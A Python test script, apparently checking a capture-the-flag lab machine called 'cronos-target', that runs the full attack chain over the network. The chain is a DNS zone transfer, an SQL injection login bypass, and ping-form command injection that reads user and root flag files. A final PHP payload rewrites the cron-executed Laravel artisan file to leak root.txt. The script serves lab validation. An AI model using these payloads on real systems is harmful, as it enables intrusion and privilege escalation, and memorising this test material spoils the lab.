#!/usr/bin/env python3
"""Network-only test: actual BIND AXFR -> mysqli SQLi -> OS command -> cron root."""
import os,sys,time,shlex,socket
import requests
import dns.query,dns.zone,dns.resolver,dns.reversename,dns.rdatatype

IP=socket.gethostbyname("cronos-target")
BASE="http://cronos-target"
FLAGS={k:os.environ["FLAG_"+k.upper()] for k in ("dns","sql","user","root")}
def demand(ok,msg):
    if not ok:raise AssertionError(msg)

# No privileged target filesystem access; only actual DNS over the network.
resolver=dns.resolver.Resolver(configure=False)
resolver.nameservers=[IP]
resolver.timeout=3
resolver.lifetime=7
reverse=dns.reversename.from_address(IP)
ptr=[str(x.target).rstrip(".") for x in resolver.resolve(reverse,"PTR")]
demand("ns1.cronos.test" in ptr,"Reverse PTR does not identify nameserver")
zone=dns.zone.from_xfr(dns.query.xfr(IP,"cronos.test",timeout=8))
names={str(x) for x in zone.nodes}
demand("admin" in names and "www" in names and "_stage" in names,"AXFR missing original vhost or stage TXT")
txt=zone.find_rdataset("_stage",dns.rdatatype.TXT)
demand(any(FLAGS["dns"] in t.to_text() for t in txt),"DNS Flag not from real BIND zone")
print("PASS 01: real reverse PTR + TCP AXFR reveals admin VHost and DNS Flag",flush=True)

home=requests.get(BASE+"/",timeout=12)
demand(home.status_code==200 and "Apache" in home.text,"Default IP landing missing")
laravel=requests.get(BASE+"/",headers={"Host":"cronos.test"},timeout=15)
set_cookie=laravel.headers.get("Set-Cookie","")
demand(laravel.status_code==200 and "Cronos" in laravel.text
       and all(x.lower() in laravel.text.lower() for x in ("Documentation","Laracasts","News","Forge","GitHub")),
       "Cronos public Laravel landing page or its original resource links are missing")
css=requests.get(BASE+"/cronos.css",headers={"Host":"cronos.test"},timeout=12)
demand(css.status_code==200 and ".landing" in css.text,"Cronos landing page stylesheet is not served by the Laravel VHost")
www=requests.get(BASE+"/",headers={"Host":"www.cronos.test"},timeout=15)
demand(www.status_code==200 and "Cronos" in www.text,"www.cronos.test does not serve the public Cronos page")

http=requests.Session()
http.headers.update({"Host":"admin.cronos.test"})
admin=http.get(BASE+"/index.php",timeout=12)
demand(admin.status_code==200 and "Username" in admin.text,"Admin VHost unavailable")
unauth=http.get(BASE+"/welcome.php",allow_redirects=False,timeout=12)
demand(unauth.status_code in (301,302,303) and "index.php" in unauth.headers.get("Location",""),"Auth boundary missing")
bad=http.post(BASE+"/index.php",data={"username":"admin","password":"wrong"},timeout=12)
demand("invalid" in bad.text.lower(),"Wrong password should fail")
p=http.post(BASE+"/index.php",data={"username":"' or 1=1-- -","password":"x"},timeout=12)
demand(p.status_code==200 and "Net Tool" in p.text,"Native mysqli SQL injection bypass failed")
demand(FLAGS["sql"] in p.text,"DB-backed authenticated notice Flag missing")
print("PASS 02: PHP mysqli SQL injection, real session auth and seeded DB Flag",flush=True)

normal=http.post(BASE+"/welcome.php",data={"command":"ping -c 1","host":"127.0.0.1"},timeout=12)
demand(normal.status_code==200 and ("bytes from" in normal.text.lower() or "min/avg" in normal.text.lower()),"Real ping unavailable")
cmd=http.post(BASE+"/welcome.php",data={"command":"ping -c 1","host":"127.0.0.1; id; cat /home/noulis/user.txt"},timeout=12)
demand(cmd.status_code==200 and "uid=33(www-data)" in cmd.text and FLAGS["user"] in cmd.text,
       f"Actual www-data command injection or User Flag missing: HTTP {cmd.status_code}, UID visible={'uid=33(www-data)' in cmd.text}, expected flag visible={FLAGS['user'] in cmd.text}")
print("PASS 03: system ping and PHP exec argument injection; www-data gets User Flag",flush=True)

# Emulate malicious editing of the real Laravel artisan PHP file through www-data.
# Keep the genuine Laravel application and append a short root-only proof action
# at its PHP opening tag, exactly the writable-file cron trust boundary.
inject='$p="/var/www/laravel/artisan"; $s=file_get_contents($p); $needle="<?php"; $payload="<?php file_put_contents(\\\"/tmp/cronos-root-proof\\\",file_get_contents(\\\"/root/root.txt\\\"));"; if(strpos($s,"cronos-root-proof")===false) file_put_contents($p,str_replace($needle,$payload,$s));'
payload="127.0.0.1; php -r "+shlex.quote(inject)
before=http.post(BASE+"/welcome.php",data={"command":"ping -c 1","host":"127.0.0.1; cat /root/root.txt 2>/dev/null"},timeout=14)
demand(FLAGS["root"] not in before.text,"Root Flag readable by www-data before cron execution")
attack=http.post(BASE+"/welcome.php",data={"command":"ping -c 1","host":payload},timeout=14)
demand(attack.status_code==200,"Cannot reach command injection to alter writable artisan")
for t in range(100):
    probe=http.post(BASE+"/welcome.php",data={"command":"ping -c 1","host":"127.0.0.1; cat /tmp/cronos-root-proof 2>/dev/null"},timeout=14)
    if FLAGS["root"] in probe.text:
        print("PASS 04: real root cron executed www-data-owned Laravel artisan and wrote exact Root Flag",flush=True)
        sys.exit(0)
    time.sleep(1)
raise AssertionError("Root cron execution not observed within 100 seconds")
